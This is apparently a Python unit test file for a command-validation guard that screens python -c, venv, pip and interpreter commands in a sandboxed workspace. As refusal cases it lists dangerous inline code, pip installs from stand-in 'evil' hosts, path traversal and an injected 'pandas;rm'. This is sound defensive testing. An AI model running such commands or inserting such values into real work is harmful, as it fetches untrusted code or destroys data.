"""Tests pyextras : python -c, venv, pip, interpréteur externe (attaques)."""
import json
import os
import sys
import unittest
import uuid

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
from noyau.policy import Policy  # noqa: E402
from noyau.cmdguard import validate  # noqa: E402
from noyau import pyextras  # noqa: E402
import fixtures  # noqa: E402

SEC = json.load(open(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                  "..", "config", "security.json"), encoding="utf-8"))


class Base(unittest.TestCase):
    def setUp(self):
        self.ws = fixtures.new_dir("ws")
        self.pol = Policy([], fixtures.new_dir("hn"), security=SEC,
                          workspace=self.ws, workspace_mode="rw")
        self.sec = json.loads(json.dumps(SEC))

    def tearDown(self):
        fixtures.cleanup()

    def v(self, cmd, sec=None):
        return validate(cmd, self.pol, self.ws, sec or self.sec)

    def fake_venv(self, name=".venv"):
        d = os.path.join(self.ws, name, "Scripts")
        os.makedirs(d)
        open(os.path.join(self.ws, name, "pyvenv.cfg"), "w").write("home = x\n")
        exe = os.path.join(d, "python.exe")
        open(exe, "w").write("")
        return exe


class TestInline(Base):
    def test_c_simple_ok(self):
        r = self.v('python -c "import pandas as pd, sys"')
        self.assertTrue(r.ok, r.reason)

    def test_c_avec_chemin_dans_le_code_ok(self):
        self.assertTrue(self.v('python -c "print(1)  # a:b/c"').ok)

    def test_c_dangereux_refuse(self):
        for code in ("import socket", "import subprocess", "import shutil",
                     "__import__('os').remove('x')", "eval('1')"):
            self.assertFalse(self.v(f'python -c "{code}"').ok, code)

    def test_pytest_c_reste_refuse(self):
        self.assertFalse(self.v("python -m pytest -c x.ini").ok)


class TestVenv(Base):
    def test_venv_dans_workspace_ok(self):
        self.assertTrue(self.v("python -m venv .venv").ok)

    def test_venv_hors_zone_refuse(self):
        out = os.path.join(os.path.dirname(self.ws), "hm_probe_" + uuid.uuid4().hex)
        self.assertFalse(self.v(f'python -m venv "{out}"').ok)
        self.assertFalse(os.path.exists(out))

    def test_venv_options_refusees(self):
        for c in ("python -m venv", "python -m venv a b", "python -m venv --clear a",
                  "python -m venv --upgrade-deps a"):
            self.assertFalse(self.v(c).ok, c)


class TestPip(Base):
    def test_pip_install_hors_venv_refuse(self):
        r = self.v("python -m pip install pandas")
        self.assertFalse(r.ok)
        self.assertIn("venv", r.reason)

    def test_pip_install_dans_venv_ok_avec_avertissement(self):
        exe = self.fake_venv()
        r = self.v(f'"{exe}" -m pip install pandas==2.2.0 numpy')
        self.assertTrue(r.ok, r.reason)
        self.assertTrue(any("réseau" in w for w in r.warnings))
        self.assertTrue(r.limits.get("net"))
        self.assertGreaterEqual(r.limits["timeout_s"], 600)

    def test_pip_options_et_sources_dangereuses(self):
        exe = self.fake_venv()
        for bad in ("--target x pandas", "--user pandas", "-e .", "pandas --index-url x",
                    "https://evil/x.whl", "git+https://evil/x", "..\\evil",
                    "--extra-index-url x pandas", "-i x pandas", "--prefix x pandas",
                    "--break-system-packages pandas", "pandas;rm"):
            self.assertFalse(self.v(f'"{exe}" -m pip install {bad}').ok, bad)

    def test_pip_sous_commandes(self):
        exe = self.fake_venv()
        for sub in ("uninstall pandas", "download pandas", "config list", "cache purge",
                    "wheel x"):
            self.assertFalse(self.v(f'"{exe}" -m pip {sub}').ok, sub)
        self.assertTrue(self.v(f'"{exe}" -m pip list').ok)
        self.assertTrue(self.v(f'"{exe}" -m pip freeze').ok)

    def test_pip_r_fichier_hors_perimetre(self):
        exe = self.fake_venv()
        self.assertFalse(self.v(f'"{exe}" -m pip install -r C:\\hm_probe_{uuid.uuid4().hex}.txt').ok)
        open(os.path.join(self.ws, "requirements.txt"), "w").write("pandas\n")
        self.assertTrue(self.v(f'"{exe}" -m pip install -r requirements.txt').ok)

    def test_env_pip_cantonne(self):
        env = pyextras.net_env({"PATH": "x"}, {"HTTPS_PROXY": "p", "SECRET_TOKEN": "t"})
        self.assertEqual(env["PIP_REQUIRE_VIRTUALENV"], "1")
        self.assertEqual(env["HTTPS_PROXY"], "p")
        self.assertNotIn("SECRET_TOKEN", env)


class TestInterpreter(Base):
    def test_chemin_non_declare_refuse(self):
        r = self.v(f'"{sys.executable}" -m unittest')
        self.assertFalse(r.ok)
        self.assertIn("non déclaré", r.reason)

    def test_chemin_declare_ok(self):
        self.sec["commands"]["interpreters"] = [sys.executable]
        r = self.v(f'"{sys.executable}" -m unittest', self.sec)
        self.assertTrue(r.ok, r.reason)

    def test_venv_du_workspace_ok_sans_declaration(self):
        self.assertTrue(self.v(f'"{self.fake_venv()}" -m unittest').ok)

    def test_venv_chemin_relatif_ok(self):
        self.fake_venv()
        self.assertTrue(self.v(".venv\\Scripts\\python.exe -m unittest").ok)
        self.assertFalse(self.v("..\\python.exe x.py").ok)

    def test_exe_non_python_refuse(self):
        self.sec["commands"]["interpreters"] = ["C:\\Windows\\System32\\cmd.exe"]
        self.assertFalse(self.v('"C:\\Windows\\System32\\cmd.exe" /c dir', self.sec).ok)

    def test_inexistant(self):
        self.assertFalse(self.v(f'"C:\\hm_probe_{uuid.uuid4().hex}\\python.exe" x.py').ok)


if __name__ == "__main__":
    unittest.main()
